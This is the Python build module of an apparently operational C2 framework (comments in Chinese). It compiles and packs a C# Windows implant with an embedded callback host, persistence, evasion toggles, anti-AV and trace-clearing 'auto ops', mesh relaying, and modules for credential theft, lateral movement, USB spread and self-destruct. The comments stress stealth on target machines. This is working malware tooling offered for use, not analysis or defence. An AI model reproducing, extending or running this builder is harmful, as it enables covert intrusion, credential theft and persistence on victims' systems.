# -*- coding: utf-8 -*-
"""C# 原生植入体生成器。

为什么单独开一条轨，而不是把 Python 版继续压缩
    Python 版体积下限被 CPython 运行时锁死：PyInstaller onefile 无论怎么
    裁剪，python3xx.dll 那 6.66MB 都在。想再往下走只有两条路，换语言。
    或者要求目标机自带解释器（等于不可用）。
    C# 走的是 Windows 自带的 .NET Framework，目标机不需要装任何东西，
    产物只有几十 KB，且进程特征是「一个普通 .NET 程序」，比 PyInstaller
    的「自解压 + 释放到 %TEMP%\\_MEIxxxx」干净得多。

编译工具链
    直接用系统自带 csc.exe（.NET Framework 4.0 起随 Windows 预装），
    不依赖 Visual Studio / MSBuild / dotnet SDK。四个候选路径依次探测，
    64 位优先（产物可直接在 32/64 位系统跑，因为 /platform:anycpu 更通用，
    但 X25519 用 BigInteger，anycpu 在 32 位下有 JIT 开销，故默认 x64）。

与 Python 版的差异（有意为之）
    * 命令集是 Python 版的子集：文件、进程、shell、驻留、U 盘、自毁。
      能力包（plugins）机制没有移植，那是 Python 生态红利，C# 里做同等
      效果要动态编译，收益不抵成本。
    * 没有 DNS 传输：DNS 隧道需要精细的 base32 分块与分页重组，
      在 C# 里重写一遍的边际收益很低，TCP/HTTP 已覆盖绝大多数场景。
"""

import base64
import hashlib
import json
import os
import secrets
import subprocess
import tempfile
import threading
import functools

from .. import __version__
from .cs_toolchain import CSC_CANDIDATES, REFS_CANDIDATES, REFS_NEEDED, find_csc, find_refs  # noqa: F401


HERE = os.path.dirname(os.path.abspath(__file__))
CS_DIR = os.path.join(HERE, "cs")

CONFIG_TMPL = '''// 构建期生成，请勿手工编辑
// 所有参数都以常量形式编译进 IL，运行时不读取任何外部配置文件。
namespace Yj
{
    public static class Cfg
    {
        public const string Host = %(host)s;
        public const int Port = %(port)d;
        public const string Transport_ = %(transport)s;
        public const string Mode = %(mode)s;
        public static int Sleep = %(sleep)d;
        public static int Jitter = %(jitter)d;
        public const string ServerPubB64 = %(server_pub)s;
        public const string ServerP256PubB64 = %(server_p256_pub)s;
        public const string BuildIdB64 = %(build_id)s;
        public const string BuildTokenB64 = %(build_token)s;
        public const string UriPoll = %(uri_poll)s;
        public const string UserAgent = %(user_agent)s;
        public const string KillDate = %(kill_date)s;
        public const bool Debug = %(debug)s;
        public const bool AutoPersist = %(autopersist)s;
        public const bool AutoHide = %(autohide)s;
        public const string PersistMethod = %(persist_method)s;
        // 对抗层开关：编译期决定，运行时无法被配置文件改写
        public const bool Evasion = %(evasion)s;
        public const bool EvasionStrict = %(evasion_strict)s;
        // 全自动行动：上线后自己把对抗/持久化/清痕迹/杀软对策跑一遍，
        // 操作员不需要下发任何命令。
        public const bool AutoOps = %(auto_ops)s;
        public const string AutoOpsLevel = %(auto_ops_level)s;
        public const string Ver = %(ver)s;
        public const string RhythmJson = %(rhythm_json)s;
        // 内嵌端点表：字段顺序固定（与 YjEndpoints.cs 对齐）：
        // id, priority, transport, mode, host, port, uri_poll, user_agent,
        // dns_domain, resolver, resolver_port
        public static readonly string[][] Endpoints = new string[][] {
            %(endpoints)s
        };
        public const string MeshMode = %(mesh_mode)s;
        public const int RelayPort = %(relay_port)d;
        public const bool MeshPreferRelay = %(mesh_prefer)s;
        public const int MeshMaxHops = %(mesh_max_hops)d;
        public const int MeshMaxChildren = %(mesh_max_children)d;
        public const bool MeshDiscoveryEnabled = %(mesh_disc)s;
        public const int MeshDiscoveryPort = %(mesh_disc_port)d;
        public const int MeshDiscoveryIntervalMs = %(mesh_disc_interval)d;
        public const int MeshDiscoveryTimeoutMs = %(mesh_disc_timeout)d;
        public static readonly string[][] MeshParentCandidates = new string[][] {
            %(mesh_candidates)s
        };
    }
}
'''


def _q(s):
    """C# 字符串字面量转义。"""
    out = []
    for ch in s:
        if ch == "\\":
            out.append("\\\\")
        elif ch == '"':
            out.append('\\"')
        elif ch == "\n":
            out.append("\\n")
        elif ch == "\r":
            out.append("\\r")
        elif ch == "\t":
            out.append("\\t")
        elif ord(ch) < 0x20:
            out.append("\\u%04x" % ord(ch))
        else:
            out.append(ch)
    return '"' + "".join(out) + '"'


def _pick_server_pub(server, spec_dict):
    """解析 X25519 服务端公钥 override；返回 (override 原值, 采用的公钥)。"""
    pub_override = spec_dict.get("server_pub_b64") if isinstance(spec_dict, dict) else None
    if not pub_override:
        return None, server.server_pub
    try:
        pub = base64.b64decode(pub_override)
    except Exception:
        raise RuntimeError("server_pub_b64 不是合法的 base64")
    if len(pub) != 32:
        raise RuntimeError("server_pub_b64 解出 %d 字节，X25519 公钥必须 32 字节" % len(pub))
    return pub_override, pub


def _cs_endpoints(endpoints):
    """把 BuildSpec 的规范化端点列表渲染成 C# 字符串数组行。"""
    rows = []
    for ep in endpoints or []:
        vals = [
            str(ep.get("id", "")),
            str(int(ep.get("priority", 0) or 0)),
            str(ep.get("transport", "tcp")),
            str(ep.get("mode", "session")),
            str(ep.get("host", "")),
            str(int(ep.get("port", 0) or 0)),
            str(ep.get("uri_poll", "/api/v1/status")),
            str(ep.get("user_agent", "")),
            str(ep.get("dns_domain", "")),
            str(ep.get("resolver", "")),
            str(int(ep.get("resolver_port", 0) or 0)),
        ]
        rows.append("new string[] { " + ", ".join(_q(v) for v in vals) + " }")
    return ",\n            ".join(rows)


def _cs_mesh_values(spec, spec_dict):
    mesh = getattr(spec, "mesh", None) or {}
    disc = mesh.get("discovery") or {}
    rows = ['new string[] { %s, %s }' % (_q(str(c.get("host", ""))),
                                         _q(str(int(c.get("port", 0)))))
            for c in (mesh.get("parent_candidates") or [])]
    return {"mesh_mode": _q(mesh.get("mode", "off")),
            "relay_port": int(spec_dict.get("relay_port") or 0),
            "mesh_prefer": "true" if mesh.get("prefer_relay") else "false",
            "mesh_max_hops": int(mesh.get("max_hops", 3)),
            "mesh_max_children": int(mesh.get("max_children", 16)),
            "mesh_disc": "true" if disc.get("enabled") else "false",
            "mesh_disc_port": int(disc.get("port", 37020) or 37020),
            "mesh_disc_interval": int(float(disc.get("interval_s", 3) or 3) * 1000),
            "mesh_disc_timeout": int(float(disc.get("timeout_s", 15) or 15) * 1000),
            "mesh_candidates": ",\n            ".join(rows),
            "rhythm_json": _q(json.dumps(getattr(spec, "rhythm", {}) or {}, ensure_ascii=False, separators=(",", ":")))}


def _resolve_p256_pub(server, spec_dict, pub_override):
    """解析 v4 服务端 P-256 公钥：显式 override 优先，其次取 server 当前公钥。"""
    p256_override = spec_dict.get("server_p256_pub_b64") if isinstance(spec_dict, dict) else None
    if p256_override:
        try:
            p256_pub = base64.b64decode(p256_override)
        except Exception:
            raise RuntimeError("server_p256_pub_b64 不是合法的 base64")
        if len(p256_pub) != 65 or p256_pub[0] != 4:
            raise RuntimeError("server_p256_pub_b64 解出 %d 字节，P-256 公钥必须为 65 字节未压缩点"
                               % len(p256_pub))
        return p256_pub
    if not pub_override:
        return getattr(server, "server_p256_pub", None)
    return None


_CS_BUILD_LOCK = threading.Lock()


def _serial_build(fn):
    @functools.wraps(fn)
    def wrapped(*a, **kw):
        # csc/加壳器共用同名的 out_path / out_path.pk；同名并发构建会互相
        # 截断对方正在写的 PE。构建属于低频重操作，直接全局串行最稳。
        with _CS_BUILD_LOCK:
            return fn(*a, **kw)
    return wrapped


@_serial_build
def build_cs(server, spec_dict, spec_obj=None):
    """编译一个 C# 植入体，返回与 linux_builder.build_linux 同构的结果字典。

    spec_dict 字段与 Linux 轨基本一致，额外支持:
        icon       .ico 路径（可选）
        console    True 则编成控制台程序（调试用）
        server_pub_b64
                   目标服务端公钥（base64）。跨机部署时必须显式传入。
                   默认取构建这台的 server.server_pub，也就是「载荷只能连回
                   构建它的那台服务端」，这是密码学约束：植入体里内嵌的
                   Cfg.ServerPubB64 必须与真正要连的那台服务器的私钥配对，
                   PSK 由 (server_pub, build_token) 推导，与私钥无关。
                   所以只要用远端公钥构建、并把 build 记录登记到远端库，
                   载荷就能连远端。远端是 Linux 没有 csc.exe，只能在
                   本地构建，这个参数就是为此存在。
        build_id_hex / build_token_hex
                   复用已登记的构建身份（重新打包同一载荷时用）。

    spec_obj 可直接传入已构造好的 BuildSpec。注意：cli 的 spec 是 dict，
    若直接传进来会因属性访问失败，故此处只在确为 BuildSpec 时采用。
    """
    csc, is_mono = find_csc()
    if not csc:
        raise RuntimeError(
            "当前服务端找不到 C# 编译器。\n"
            "Windows 需要 .NET Framework 4.0+（自带 csc.exe）；\n"
            "Linux 需要 Mono：apt-get install -y mono-devel")

    # 复用 BuildSpec 做默认值与校验，保证两条轨的参数语义完全一致
    from ..common.config import BuildSpec
    pub_override, default_pub = _pick_server_pub(server, spec_dict)
    if isinstance(spec_obj, BuildSpec):
        spec = spec_obj
    else:
        spec = BuildSpec(server_pub=default_pub, **{
            k: v for k, v in spec_dict.items()
            if k in ("name", "host", "port", "transport", "mode", "sleep", "jitter",
                     "uri_poll", "uri_result", "user_agent", "kill_date", "debug",
                     "build_id", "build_token", "autopersist", "autohide", "persist_method",
                     "icon", "console", "evasion", "evasion_strict", "pack",
                     "auto_ops", "auto_ops_level", "endpoints", "mesh", "relay_port", "rhythm")})

    p256_pub = _resolve_p256_pub(server, spec_dict, pub_override)

    if spec.transport == "dns":
        raise RuntimeError("C# 轨暂不支持 DNS 传输，请用 tcp / http / https")

    out_dir = os.path.join(os.path.dirname(server.cfg.path), "payloads")
    os.makedirs(out_dir, exist_ok=True)
    out_path = os.path.join(out_dir, spec.name + ".exe")

    vals = {
        "host": _q(spec.host),
        "port": int(spec.port),
        "transport": _q(spec.transport),
        "mode": _q(spec.mode),
        "sleep": int(spec.sleep),
        "jitter": int(spec.jitter),
        "server_pub": _q(base64.b64encode(spec.server_pub).decode()),
        "server_p256_pub": _q(base64.b64encode(p256_pub).decode()) if p256_pub else '""',
        "build_id": _q(base64.b64encode(spec.build_id).decode()),
        "build_token": _q(base64.b64encode(spec.build_token).decode()),
        "uri_poll": _q(spec.uri_poll),
        "user_agent": _q(spec.user_agent),
        "kill_date": _q(spec.kill_date),
        "debug": "true" if spec.debug else "false",
        "autopersist": "true" if spec.autopersist else "false",
        "autohide": "true" if spec.autohide else "false",
        "persist_method": _q(spec.persist_method),
        "evasion": "true" if spec.evasion else "false",
        "evasion_strict": "true" if spec.evasion_strict else "false",
        "auto_ops": "true" if spec.auto_ops else "false",
        "auto_ops_level": _q(spec.auto_ops_level),
        "ver": _q("%s-cs" % __version__),
        "endpoints": _cs_endpoints(getattr(spec, "endpoints", [])),
    }
    vals.update(_cs_mesh_values(spec, spec_dict))
    cfg_src = CONFIG_TMPL % vals

    tmp = tempfile.mkdtemp(prefix="yjcs_")
    cfg_path = os.path.join(tmp, "YjConfig.cs")
    with open(cfg_path, "w", encoding="utf-8", newline="\n") as fh:
        fh.write(cfg_src)

    srcs = [os.path.join(CS_DIR, "Generated", "YjProtoGen.cs"),
            os.path.join(CS_DIR, "YjCrypto.cs"),
            os.path.join(CS_DIR, "YjCryptoV4.cs"),
            os.path.join(CS_DIR, "YjProto.cs"),
            os.path.join(CS_DIR, "YjCollect.cs"),
            os.path.join(CS_DIR, "YjCredsExtra.cs"),
            os.path.join(CS_DIR, "YjLateral.cs"),
            os.path.join(CS_DIR, "YjPacks.cs"),
            os.path.join(CS_DIR, "YjStress.cs"),
            os.path.join(CS_DIR, "YjEvasion.cs"),
            os.path.join(CS_DIR, "YjEvasionDeep.cs"),
            os.path.join(CS_DIR, "YjStringsCred.cs"),
            os.path.join(CS_DIR, "YjEvasionCred.cs"),
            os.path.join(CS_DIR, "YjStringsForensics.cs"),
            os.path.join(CS_DIR, "YjEvasionForensics.cs"),
            os.path.join(CS_DIR, "YjStringsMemory.cs"),
            os.path.join(CS_DIR, "YjEvasionMemory.cs"),
            os.path.join(CS_DIR, "YjPersistEvent.cs"),
            os.path.join(CS_DIR, "YjMemHide.cs"),
            os.path.join(CS_DIR, "YjPost.cs"),
            os.path.join(CS_DIR, "YjSpoof.cs"),
            os.path.join(CS_DIR, "YjKernel.cs"),
            os.path.join(CS_DIR, "YjEvasionMemoryPart2.cs"),
            os.path.join(CS_DIR, "YjEvasionDeepPart2.cs"),
            os.path.join(CS_DIR, "YjEvasionCredPart2.cs"),
            os.path.join(CS_DIR, "YjAgent.cs"),
            os.path.join(CS_DIR, "YjRhythm.cs"),
            os.path.join(CS_DIR, "YjEndpoints.cs"),
            os.path.join(CS_DIR, "YjJson.cs"),
            os.path.join(CS_DIR, "YjAgentRuntime.cs"),
            os.path.join(CS_DIR, "YjTerm.cs"),
            os.path.join(CS_DIR, "YjXfer.cs"),
            os.path.join(CS_DIR, "YjUpdate.cs"),
            os.path.join(CS_DIR, "YjEnv.cs"),
            os.path.join(CS_DIR, "YjAdaptive.cs"),
            os.path.join(CS_DIR, "YjMesh.cs"),
            os.path.join(CS_DIR, "YjDesk.cs")] + [
            os.path.join(CS_DIR, n) for n in (
                "YjTransport.cs", "YjUtil.cs", "YjAgentIo.cs", "YjProgram.cs",
                "YjExecutorCore.cs", "YjExecutorPersist.cs", "YjExecutorUsb.cs",
                "YjExecutorExt.cs", "YjExecutorNuke.cs", "YjExecutorAuto.cs")] + [cfg_path]

    target = "exe" if spec.console else "winexe"
    # 加壳时内层必须编成 dll。.NET Framework 的 exe 带 native 入口 stub，
    # Assembly.Load(byte[]) 读到它直接抛 BadImageFormatException。
    # 壳本身是 winexe，由它对外表现为普通 exe。
    inner_path = out_path
    if spec.pack:
        target = "library"
        # 内层 dll 走随机临时名，不能是 "_" + name + ".dll"。
        # 那是一个确定性的共享路径：控制台上连点两次「生成」、
        # 或两个操作员同时用同一个 name 构建，两次 csc 会写同一个文件，
        # 后启动的进程截断前者正在写入的 PE，产物是一个头部完好、
        # 正文错位的 dll——加壳器照样能读，载荷启动即崩，
        # 而且错误现象是目标机上 "无法加载文件或程序集"，跟构建毫无关联。
        inner_path = os.path.join(
            os.path.dirname(out_path),
            "_%s_%s.dll" % (spec.name, secrets.token_hex(4)))
    # csc.exe 与 Mono 的 mcs 参数写法不同：前者用 /flag:value，后者用 -flag:value。
    # 混用会直接报「Unrecognized option」，所以按编译器分别拼。
    if is_mono:
        # Mono 必须 -nostdlib + 显式指向微软官方引用程序集。
        # 不加 -nostdlib 的话 mcs 仍会从自己的 mscorlib 里解析，
        # String.Trim(char) 这类超集重载照样会被选中，等于白配。
        refs = find_refs()
        if not refs:
            raise RuntimeError(
                "Linux 上构建 C# 需要官方 .NET Framework 引用程序集，"
                "但没找到。\n"
                "请执行：python3 tools/install_refs.py\n"
                "（Mono 自带的 mscorlib 是超集，直接用它编出来的 IL 在 "
                "Windows 上会抛 MissingMethodException，不能用）")
        cmd = [csc, "-nologo", "-nostdlib", "-target:" + target, "-optimize+",
               "-platform:x64", "-langversion:5",
               "-r:" + os.path.join(refs, "mscorlib.dll"),
               "-r:" + os.path.join(refs, "System.dll"),
               "-r:" + os.path.join(refs, "System.Core.dll"),
               "-r:" + os.path.join(refs, "System.Numerics.dll"),
               "-r:" + os.path.join(refs, "System.Drawing.dll"),
               "-r:" + os.path.join(refs, "System.Windows.Forms.dll"),
               "-out:" + inner_path]
    else:
        cmd = [csc, "/nologo", "/target:" + target, "/optimize+", "/platform:x64",
               "/r:System.Numerics.dll", "/r:System.Drawing.dll",
               "/r:System.Windows.Forms.dll", "/out:" + inner_path]
    icon = (spec.icon or "").strip()
    if icon and os.path.exists(icon):
        # mcs 只认 -win32icon:，且需要 .ico 为合法格式；失败不应阻断构建，
        # 图标只是外观，丢掉图标换来一个能跑的载荷是划算的。
        cmd.append(("-" if is_mono else "/") + "win32icon:" + icon)
    cmd += srcs

    try:
        p = subprocess.run(cmd, capture_output=True)
    finally:
        # 清理必须放在 finally 里。原先这段在 `if p.returncode != 0: raise`
        # 之后，编译一失败就直接抛出，cfg_path 原封不动留在 %TEMP%\yjcs_xxxx
        # 里——而那是一个写着 BuildToken / ServerPub 的明文 C# 文件。
        # 编译失败在开发期是常态（改错一个字符就触发），日积月累，
        # 目标机上任何能读 %TEMP% 的进程都能捞到一整套历史构建凭据。
        try:
            os.remove(cfg_path)
            os.rmdir(tmp)
        except Exception:
            pass

    # mcs 输出是 UTF-8，csc 在中文 Windows 上是 GBK。按编译器选解码，
    # 否则编译错误信息会变成一串乱码，等于白给。
    enc = "utf-8" if is_mono else "gbk"
    log = ((p.stdout or b"").decode(enc, "replace")
           + (p.stderr or b"").decode(enc, "replace"))
    if p.returncode != 0:
        # 编译失败时内层 dll 可能已经被 csc 创建了一半，或者根本没创建。
        # 不清理的话，payloads/ 目录会攒下一堆 _name_xxxx.dll 碎片，
        # 控制台的「已有载荷」列表按后缀过滤虽然看不到它们，
        # 但磁盘占用和人工排查时的干扰都是实打实的。
        try:
            if inner_path != out_path and os.path.exists(inner_path):
                os.remove(inner_path)
        except Exception:
            pass
        raise RuntimeError("C# 编译失败:\n" + log)

    # ---- 加壳 ----
    # 放在编译之后：壳的输入必须是完整的、可加载的 .NET 程序集。
    # 加壳失败不阻断交付，拿到一个能跑的明文 exe 也比拿到异常好。
    # 但要把失败原因带回给操作员，不能静默降级。
    pack_info = None
    pack_err = ""
    if spec.pack:
        try:
            from .cs_packer import pack_exe
            # keep_plain 仅在显式设置 YJ_KEEP_PLAIN 时开启
            # 常规构建不该在磁盘上留下未加壳的明文产物，那等于把加壳白做了。
            pack_info = pack_exe(inner_path, out_exe=out_path, console=spec.console,
                                 icon=spec.icon or "",
                                 keep_plain=bool(os.environ.get("YJ_KEEP_PLAIN")))
        except Exception as ex:
            pack_err = str(ex)
            # 加壳失败必须显式失败：把 /target:library 的 DLL 改名成 .exe
            # 没有 native 入口 stub，Start-Process 会报「不是有效的 Win32 应用
            # 程序」，不能把这种产物当成功交付。
            raise RuntimeError("C# 加壳失败: %s" % pack_err)
        finally:
            try:
                if os.path.exists(inner_path):
                    os.remove(inner_path)
            except Exception:
                pass

    with open(out_path, "rb") as fh:
        raw = fh.read()

    # 把这次的真实体积记下来，控制台上的「约 156 KB」就是从这儿来的。
    # 加壳和裸编译分开记：壳的压缩率会随源码增长而变，两个数字得各走各的。
    try:
        from ..common import sizes
        sizes.record(server.cfg, "cs" if pack_info else "cs_raw", len(raw))
        # 壳里还留着裸编译的体积，一起记：说明书上要写「压到多少」，
        # 这个数只能从壳的 pack_info 里拿，事后没法再算。
        if pack_info and pack_info.get("plain_size"):
            sizes.record(server.cfg, "cs_raw", pack_info["plain_size"])
    except Exception:
        pass

    # 登记 build 记录，但只在「公钥就是本机服务端」时才写本地库。
    #
    # 跨机构建（指定了远端公钥）时不能写本地库：本地库的 PSK 用本地
    # server_pub 推，载荷里内嵌的是远端公钥，两者算出的 PSK 不同。
    # 写进去只会让本地控制台的「已有载荷」多一个永远连不上的条目。
    # 登记必须在远端服务端完成，调用方拿 build_token / build_id 去登记。
    cross_machine = bool(spec_dict.get("server_pub_b64")) if not isinstance(
        spec_dict, type(None)) else False
    if not cross_machine:
        server.register_build(spec.build_id, spec.build_token, {
            "name": spec.name, "transport": spec.transport, "mode": spec.mode,
            "host": spec.host, "port": spec.port,
            "build_token": spec.build_token.hex(), "lang": "cs",
            "path": out_path, "sha256": hashlib.sha256(raw).hexdigest(),
        })

    return {
        "name": spec.name,
        "path": out_path,
        "size": len(raw),
        "sha256": hashlib.sha256(raw).hexdigest(),
        "build_id": spec.build_id.hex(),
        # build_token 必须返回：跨机构建时调用方要拿它去远端服务端登记，
        # 否则远端 psk_of() 查不到这个 build，握手直接失败。
        # 它本身不是机密，与 server_pub 一起才能推出 PSK。
        "build_token": spec.build_token.hex(),
        "cross_machine": cross_machine,
        "transport": spec.transport,
        "mode": spec.mode,
        "lang": "cs",
        "exe": True,
        "compiler": csc,
        "packed": bool(pack_info),
        "pack_plain_size": pack_info["plain_size"] if pack_info else len(raw),
        "pack_ratio": pack_info["ratio"] if pack_info else 100.0,
        "pack_error": pack_err,
        "log": log.strip(),
    }
